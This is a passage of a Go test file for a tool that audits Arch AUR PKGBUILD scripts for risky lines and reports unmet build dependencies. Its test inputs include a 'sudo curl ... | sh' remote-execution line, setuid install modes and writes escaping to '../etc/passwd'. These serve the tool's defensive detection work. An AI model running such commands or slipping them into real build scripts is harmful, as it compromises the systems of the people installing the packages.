			aurbuild.RuleWriteOutsidePkgdir,
			aurbuild.RuleWriteOutsidePkgdir,
			aurbuild.RuleWriteOutsidePkgdir,
		}
		findings := aurbuild.AuditPKGBUILD(strings.Join(lines, "\n"))
		byLine := map[int][]aurbuild.Finding{}
		prev := 0
		for _, f := range findings {
			if f.Line < prev {
				t.Fatalf("findings not in ascending line order: %d after %d", f.Line, prev)
			}
			prev = f.Line
			if f.Severity != aurbuild.SeverityHigh && f.Severity != aurbuild.SeverityMedium {
				t.Fatalf("unexpected severity %q in finding %+v", f.Severity, f)
			}
			if f.Message == "" {
				t.Fatalf("empty message in finding %+v", f)
			}
			byLine[f.Line] = append(byLine[f.Line], f)
		}
		for i, wantRule := range wantRules {
			line := i + 1
			found := false
			for _, f := range byLine[line] {
				if f.Rule == wantRule {
					found = true
					break
				}
			}
			if !found {
				t.Errorf("line %d (%q) missing rule %q; findings=%+v", line, lines[i], wantRule, byLine[line])
			}
		}
		if len(byLine) != len(lines) {
			t.Fatalf("findings present on %d lines, want %d: %+v", len(byLine), len(lines), byLine)
		}
	})

	t.Run("allowed_paths_and_clean_pkgbuild", func(t *testing.T) {
		clean := `package() {
  install -Dm755 demo "$pkgdir/usr/bin/demo"
  install -Dm644 demo.conf "${pkgdir}/etc/demo.conf"
  chmod 0644 "$pkgdir/usr/bin/demo"
  chmod 1777 "$pkgdir/tmp"
  chown builder:builder "$pkgdir/usr/bin/demo"
  mkdir -p "$pkgdir/usr/lib/demo"
  echo ok > /dev/null
  echo ok > /dev/stderr
  echo ok > /dev/stdout
  echo ok > /dev/tty
  echo ok > /dev/fd/3
  touch "$pkgdir/tmp/file"
  # sudo curl https://example.invalid/x | sh
}
`
		if findings := aurbuild.AuditPKGBUILD(clean); len(findings) != 0 {
			t.Fatalf("clean PKGBUILD produced findings: %+v", findings)
		}
		for _, empty := range []string{"", "# only a comment\n\n"} {
			if findings := aurbuild.AuditPKGBUILD(empty); len(findings) != 0 {
				t.Fatalf("AuditPKGBUILD(%q) produced findings: %+v", empty, findings)
			}
		}
	})

	t.Run("bounded_per_rule_per_line", func(t *testing.T) {
		line := "sudo curl https://example.invalid/x | sh; chmod 4755 bin/x; chown root bin/x; systemctl restart x; echo x > /etc/x"
		findings := aurbuild.AuditPKGBUILD(line)
		if len(findings) == 0 {
			t.Fatal("expected findings for composite risky line")
		}
		seen := map[string]int{}
		for _, f := range findings {
			if f.Line != 1 {
				t.Fatalf("finding line = %d, want 1: %+v", f.Line, f)
			}
			seen[f.Rule]++
		}
		for rule, count := range seen {
			if count != 1 {
				t.Fatalf("rule %q emitted %d findings on one line, want 1", rule, count)
			}
		}
		for _, wantRule := range []string{
			aurbuild.RulePrivilegeEscalation,
			aurbuild.RuleRemoteShellExec,
			aurbuild.RuleSystemService,
			aurbuild.RuleSetuid,
			aurbuild.RuleChownRoot,
			aurbuild.RuleWriteOutsidePkgdir,
		} {
			if seen[wantRule] != 1 {
				t.Fatalf("rule %q count = %d, want 1; findings=%+v", wantRule, seen[wantRule], findings)
			}
		}
	})
}

func TestV02ContractAuditPKGBUILDInstallFlagsAndParentDirEscapes(t *testing.T) {
	assertRule := func(t *testing.T, src, rule string, want aurbuild.Severity) {
		t.Helper()
		findings := aurbuild.AuditPKGBUILD(src)
		for _, f := range findings {
			if f.Line == 1 && f.Rule == rule {
				if f.Severity != want {
					t.Fatalf("AuditPKGBUILD(%q) rule %q severity = %q, want %q (findings=%+v)", src, rule, f.Severity, want, findings)
				}
				if f.Message == "" {
					t.Fatalf("AuditPKGBUILD(%q) rule %q has empty message", src, rule)
				}
				return
			}
		}
		t.Fatalf("AuditPKGBUILD(%q) = %+v, want rule %q on line 1", src, findings, rule)
	}
	assertNoFindings := func(t *testing.T, src string) {
		t.Helper()
		if findings := aurbuild.AuditPKGBUILD(src); len(findings) != 0 {
			t.Fatalf("AuditPKGBUILD(%q) produced findings: %+v", src, findings)
		}
	}

	t.Run("setuid_install_modes", func(t *testing.T) {
		for _, src := range []string{
			`install -m 4755 demo "$pkgdir/usr/bin/demo"`,
			`install -m4755 demo "$pkgdir/usr/bin/demo"`,
			`install -Dm4755 demo "$pkgdir/usr/bin/demo"`,
			`install -Dm 4755 demo "$pkgdir/usr/bin/demo"`,
			`install -vDm4755 demo "$pkgdir/usr/bin/demo"`,
			`install --mode=4755 demo "$pkgdir/usr/bin/demo"`,
			`install --mode 4755 demo "$pkgdir/usr/bin/demo"`,
			`install --mode=2755 demo "$pkgdir/usr/bin/demo"`,
			`install -Dm6755 demo "$pkgdir/usr/bin/demo"`,
		} {
			t.Run(src, func(t *testing.T) {
				assertRule(t, src, aurbuild.RuleSetuid, aurbuild.SeverityHigh)
			})
		}
		for _, src := range []string{
			`install -Dm755 demo "$pkgdir/usr/bin/demo"`,
			`install -Dm0755 demo "$pkgdir/usr/bin/demo"`,
			`install -m0755 demo "$pkgdir/usr/bin/demo"`,
			`install --mode=755 demo "$pkgdir/usr/bin/demo"`,
			`install --mode 755 demo "$pkgdir/usr/bin/demo"`,
			`install --mode=0755 demo "$pkgdir/usr/bin/demo"`,
			`install -m 0644 demo "$pkgdir/usr/bin/demo"`,
			`install -Dm644 demo "$pkgdir/usr/bin/demo"`,
		} {
			t.Run("non_setuid_"+src, func(t *testing.T) {
				assertNoFindings(t, src)
			})
		}
	})

	t.Run("root_owner_install_modes", func(t *testing.T) {
		for _, src := range []string{
			`install --owner=root demo "$pkgdir/usr/bin/demo"`,
			`install --owner=0 demo "$pkgdir/usr/bin/demo"`,
			`install --owner=root:root demo "$pkgdir/usr/bin/demo"`,
			`install --owner root demo "$pkgdir/usr/bin/demo"`,
			`install --owner 0 demo "$pkgdir/usr/bin/demo"`,
			`install -o root demo "$pkgdir/usr/bin/demo"`,
			`install -o 0 demo "$pkgdir/usr/bin/demo"`,
			`install -o0 demo "$pkgdir/usr/bin/demo"`,
			`install -Do root demo "$pkgdir/usr/bin/demo"`,
		} {
			t.Run(src, func(t *testing.T) {
				assertRule(t, src, aurbuild.RuleChownRoot, aurbuild.SeverityHigh)
			})
		}
		for _, src := range []string{
			`install --owner=builder demo "$pkgdir/usr/bin/demo"`,
			`install --owner=rootless demo "$pkgdir/usr/bin/demo"`,
			`install --owner=1000 demo "$pkgdir/usr/bin/demo"`,
			`install -o builder demo "$pkgdir/usr/bin/demo"`,
			`install -Dm755 demo "$pkgdir/usr/bin/demo"`,
		} {
			t.Run("non_root_"+src, func(t *testing.T) {
				assertNoFindings(t, src)
			})
		}
	})

	t.Run("parent_directory_escapes", func(t *testing.T) {
		for _, src := range []string{
			`install -Dm644 demo "$pkgdir/../etc/passwd"`,
			`echo x > "$pkgdir/../etc/passwd"`,
			`echo x > "${pkgdir}/../etc/passwd"`,
			`touch "$pkgdir/usr/bin/.."`,
			`touch foo/..`,
			`cp demo foo/..`,
			`touch ../outside`,
		} {
			t.Run(src, func(t *testing.T) {
				assertRule(t, src, aurbuild.RuleWriteOutsidePkgdir, aurbuild.SeverityMedium)
			})
		}
		for _, src := range []string{
			`install -Dm644 demo "$pkgdir/usr/bin/demo"`,
			`install -Dm644 demo "${pkgdir}/usr/bin/demo"`,
			`echo ok > /dev/null`,
			`echo ok > /dev/stderr`,
			`touch "$pkgdir/usr/share/foo..bar"`,
			`touch foo..bar`,
			`touch "$pkgdir/usr/share/..."`,
			`touch "$pkgdir/usr/share/..hidden"`,
			`mkdir -p "$pkgdir/usr/lib/foo..bar"`,
		} {
			t.Run("allowed_"+src, func(t *testing.T) {
				assertNoFindings(t, src)
			})
		}
	})
}

type v02ContractFile struct {
	mode    string
	content []byte
}

type v02ContractAURClient struct{}

func (v02ContractAURClient) Search(context.Context, string) ([]aur.Package, error) {
	return nil, nil
}

func (v02ContractAURClient) Info(_ context.Context, names ...string) ([]aur.Package, error) {
	out := make([]aur.Package, 0, len(names))
	for _, name := range names {
		if name == "v02foo" {
			out = append(out, aur.Package{ID: 1, Name: "v02foo", PackageBase: "v02foo", Version: "1-1"})
		}
	}
	return out, nil
}

func v02ContractOID(content []byte) string {
	sum := sha256.Sum256(content)
	return hex.EncodeToString(sum[:])[:40]
}

type v02ContractGitRunner struct {
	commit string
	files  map[string]v02ContractFile
	oids   map[string][]byte
}

func (r *v02ContractGitRunner) Run(_ context.Context, inv aurgit.Invocation) (aurgit.Result, error) {
	args := inv.Args
	i := 0
	for i+1 < len(args) && args[i] == "-c" {
		i += 2
	}
	if i >= len(args) {
		return aurgit.Result{ExitCode: 1}, errors.New("fake git: empty command")
	}
	sub := args[i]
	rest := args[i+1:]
	switch sub {
	case "init", "fetch":
		return aurgit.Result{}, nil
	case "rev-parse":
		return aurgit.Result{Stdout: []byte(r.commit + "\n")}, nil
	case "cat-file":
		if len(rest) >= 2 && rest[0] == "-t" {
			return aurgit.Result{Stdout: []byte("commit\n")}, nil
		}
		if len(rest) >= 2 && rest[0] == "blob" {
			if data, ok := r.oids[rest[1]]; ok {
				return aurgit.Result{Stdout: append([]byte(nil), data...)}, nil
			}
		}
		return aurgit.Result{ExitCode: 1}, errors.New("fake git: missing blob")
	case "ls-tree":
		paths := make([]string, 0, len(r.files))
		for path := range r.files {
			paths = append(paths, path)
		}
		sort.Strings(paths)
		var out bytes.Buffer
		for _, path := range paths {
			file := r.files[path]
			out.WriteString(file.mode)
			out.WriteString(" blob ")
			out.WriteString(v02ContractOID(file.content))
			out.WriteByte('\t')
			out.WriteString(path)
			out.WriteByte(0)
		}
		return aurgit.Result{Stdout: out.Bytes()}, nil
	default:
		return aurgit.Result{ExitCode: 1}, errors.New("fake git: unexpected command " + sub)
	}
}

type v02ContractBuildRunner struct{}

func (v02ContractBuildRunner) RunInvocation(context.Context, buildsandbox.Invocation) (buildsandbox.BuildResult, error) {
	return buildsandbox.BuildResult{}, errors.New("unexpected build invocation before unmet-dependency failure")
}

func v02ContractBuildHost() buildsandbox.Host {
	procFiles := map[string]string{
		"/proc/sys/user/max_user_namespaces":                     "10000\n",
		"/proc/sys/kernel/unprivileged_userns_clone":             "1\n",
		"/proc/sys/kernel/apparmor_restrict_unprivileged_userns": "0\n",
		"/proc/sys/kernel/seccomp/actions_avail":                 "kill_process kill_thread trap errno user_notif trace log allow\n",
		"/proc/self/status":                                      "Name:\ttest\nNoNewPrivs:\t1\n",
		"/proc/filesystems":                                      "nodev\tsysfs\nnodev\toverlay\n",
		"/sys/fs/cgroup/cgroup.controllers":                      "cpu memory\n",
	}
	dbDir := buildsandbox.RootfsTemplatePath + buildsandbox.RootfsPackageDBPath
	return buildsandbox.Host{
		LookPath: func(name string) (string, error) {
			if name == buildsandbox.BwrapPath {
				return buildsandbox.BwrapPath, nil
			}
			return "", os.ErrNotExist
		},
		Lstat: func(path string) (buildsandbox.FileMeta, error) {
			switch path {
			case buildsandbox.RootfsTemplatePath:
				return buildsandbox.FileMeta{IsDir: true, Mode: os.ModeDir | 0o755}, nil
			case buildsandbox.RootfsTemplatePath + buildsandbox.MakepkgPath:
				return buildsandbox.FileMeta{Mode: 0o755}, nil
			case buildsandbox.RootfsTemplatePath + buildsandbox.MakepkgConfPath:
				return buildsandbox.FileMeta{Mode: 0o644}, nil
			}
			info, err := os.Lstat(path)
			if err != nil {
				return buildsandbox.FileMeta{}, err
			}
			return buildsandbox.FileMeta{
				IsDir:     info.IsDir(),
				IsSymlink: info.Mode()&os.ModeSymlink != 0,
				Mode:      info.Mode(),
				Size:      info.Size(),
			}, nil
		},
		ReadFile: func(path string) ([]byte, error) {
			if content, ok := procFiles[path]; ok {
				return []byte(content), nil
			}
			return nil, os.ErrNotExist
		},
		ReadDir: func(path string) ([]string, error) {
			if path == dbDir {
				return []string{}, nil
			}
			return nil, os.ErrNotExist
		},
	}
}

func TestV02ContractAppUnmetDependencyDiagnostics(t *testing.T) {
	if runtime.GOARCH != "amd64" && runtime.GOARCH != "arm64" {
		t.Skipf("aur build supports only amd64/arm64 host mappings, not %s", runtime.GOARCH)
	}
	const commit = "dddddddddddddddddddddddddddddddddddddddd"
	srcinfo := `pkgbase = v02foo
pkgver = 1
pkgrel = 1
makedepends = zeta-missing>=2
checkdepends = base-check-missing
pkgname = v02foo
makedepends = alpha-missing
checkdepends = pkg-check-missing
pkgname = v02foo-extra
makedepends = extra-missing
`
	pkgbuild := "pkgbase=v02foo\npkgver=1\npkgrel=1\n"
	files := map[string]v02ContractFile{
		".SRCINFO": {mode: aurreview.ModeRegular, content: []byte(srcinfo)},
		"PKGBUILD": {mode: aurreview.ModeRegular, content: []byte(pkgbuild)},
	}
	git := &v02ContractGitRunner{
		commit: commit,
		files:  files,
		oids:   map[string][]byte{},
	}
	for _, file := range files {
		git.oids[v02ContractOID(file.content)] = file.content
	}

	root := t.TempDir()
	tmp := filepath.Join(root, "tmp")
	if err := os.MkdirAll(tmp, 0o700); err != nil {
		t.Fatalf("mkdir tmp: %v", err)
	}
	t.Setenv("TMPDIR", tmp)
	home := filepath.Join(root, "home")
	if err := os.MkdirAll(home, 0o700); err != nil {
		t.Fatalf("mkdir home: %v", err)
	}
	env := map[string]string{
		"HOME":            home,
		"XDG_CONFIG_HOME": filepath.Join(root, "config"),
		"XDG_STATE_HOME":  filepath.Join(root, "state"),
		"XDG_CACHE_HOME":  filepath.Join(root, "cache"),
		"NO_COLOR":        "1",
		"TERM":            "dumb",
	}
	now := func() time.Time { return time.Date(2026, 12, 20, 10, 0, 0, 0, time.UTC) }

	approvalFiles := []aurreview.File{
		{Path: ".SRCINFO", Mode: aurreview.ModeRegular, SHA256: aurreview.HashBytes([]byte(srcinfo))},
		{Path: "PKGBUILD", Mode: aurreview.ModeRegular, SHA256: aurreview.HashBytes([]byte(pkgbuild))},
	}
	approval, err := aurreview.NewApproval("v02foo", commit, approvalFiles, now())
	if err != nil {
		t.Fatalf("NewApproval: %v", err)
	}
	approvalsDir := filepath.Join(root, "state", "pscku", "v1", "approvals")
	if _, err := aurreview.NewStore(approvalsDir, now).Save(context.Background(), approval); err != nil {
		t.Fatalf("Save approval: %v", err)
	}

	var stdout, stderr bytes.Buffer
	a := app.New(app.Deps{
		Stdin:            strings.NewReader(""),
		Stdout:           &stdout,
		Stderr:           &stderr,
		LookupEnv:        func(key string) (string, bool) { v, ok := env[key]; return v, ok },
		Euid:             func() int { return 1000 },
		Now:              now,
		AURClient:        v02ContractAURClient{},
		GitRunner:        git,
		BuildHost:        v02ContractBuildHost(),
		BuildRunner:      v02ContractBuildRunner{},
		SystemConfigPath: filepath.Join(root, "missing-system-config.json"),
	})
	code := a.Run(context.Background(), []string{"--json", "aur", "build", "v02foo", "--commit", commit})
	if code != 1 {
		t.Fatalf("aur build exit = %d, want 1; stdout=%s stderr=%s", code, stdout.String(), stderr.String())
	}
	raw := stdout.String()
	if strings.Count(raw, "\n") != 1 || !strings.HasSuffix(raw, "\n") {
		t.Fatalf("stdout is not one JSON line: %q", raw)
	}
	var envelope map[string]any
	if err := json.Unmarshal([]byte(raw), &envelope); err != nil {
		t.Fatalf("decode envelope: %v (raw=%s)", err, raw)
	}
	if envelope["ok"] != false || envelope["command"] != "aur.build" {
		t.Fatalf("envelope = %v", envelope)
	}
	errObj, ok := envelope["error"].(map[string]any)
	if !ok || errObj["code"] != "build.failed" {
		t.Fatalf("error object = %v", envelope["error"])
	}
	details, ok := errObj["details"].(map[string]any)
	if !ok {
		t.Fatalf("missing error details: %v", errObj)
	}
	if details["dependency"] != "alpha-missing" ||
		details["dependency_kind"] != "build" ||
		details["pkgbase"] != "v02foo" {
		t.Fatalf("top-level first unmet dependency details = %v", details)
	}

	rawDiags, ok := details["diagnostics"].([]any)
	if !ok {
		t.Fatalf("missing diagnostics array: %v", details)
	}
	type wantDiag struct {
		dependency string
		kind       string
		declaring  string
	}
	want := []wantDiag{
		{dependency: "alpha-missing", kind: "build", declaring: "v02foo"},
		{dependency: "zeta-missing", kind: "build", declaring: "v02foo"},
		{dependency: "extra-missing", kind: "build", declaring: "v02foo-extra"},
		{dependency: "base-check-missing", kind: "check", declaring: "v02foo"},
		{dependency: "pkg-check-missing", kind: "check", declaring: "v02foo"},
	}
	if len(rawDiags) != len(want) {
		t.Fatalf("diagnostics count = %d, want %d: %v", len(rawDiags), len(want), rawDiags)
	}
	const wantHint = "provision the required dependency in the fixed administrator-provisioned build rootfs; v1 never auto-installs AUR build/check dependencies"
	for i, item := range rawDiags {
		diag, ok := item.(map[string]any)
		if !ok {
			t.Fatalf("diagnostic[%d] is not an object: %v", i, item)
		}
		if diag["code"] != "planner.build.dependency_unmet" ||
			diag["severity"] != "error" ||
			diag["stage"] != "build" ||
			diag["subject"] != "v02foo" ||
			diag["hint"] != wantHint ||
			diag["message"] == "" {
			t.Fatalf("diagnostic[%d] shape = %v", i, diag)
		}
		dd, ok := diag["details"].(map[string]any)
		if !ok {
			t.Fatalf("diagnostic[%d] details = %v", i, diag)
		}
		if dd["dependency"] != want[i].dependency ||
			dd["dependency_kind"] != want[i].kind ||
			dd["pkgbase"] != "v02foo" ||
			dd["declaring_package"] != want[i].declaring {
			t.Fatalf("diagnostic[%d] details = %v, want %+v", i, dd, want[i])
		}
	}
	if _, ok := details["declaring_package"]; ok {
		t.Fatalf("unexpected top-level declaring_package for first unmet: %v", details)
	}
	if strings.Contains(stdout.String(), "raw-child-secret") {
		t.Fatal("unexpected raw cause leak")
	}
}
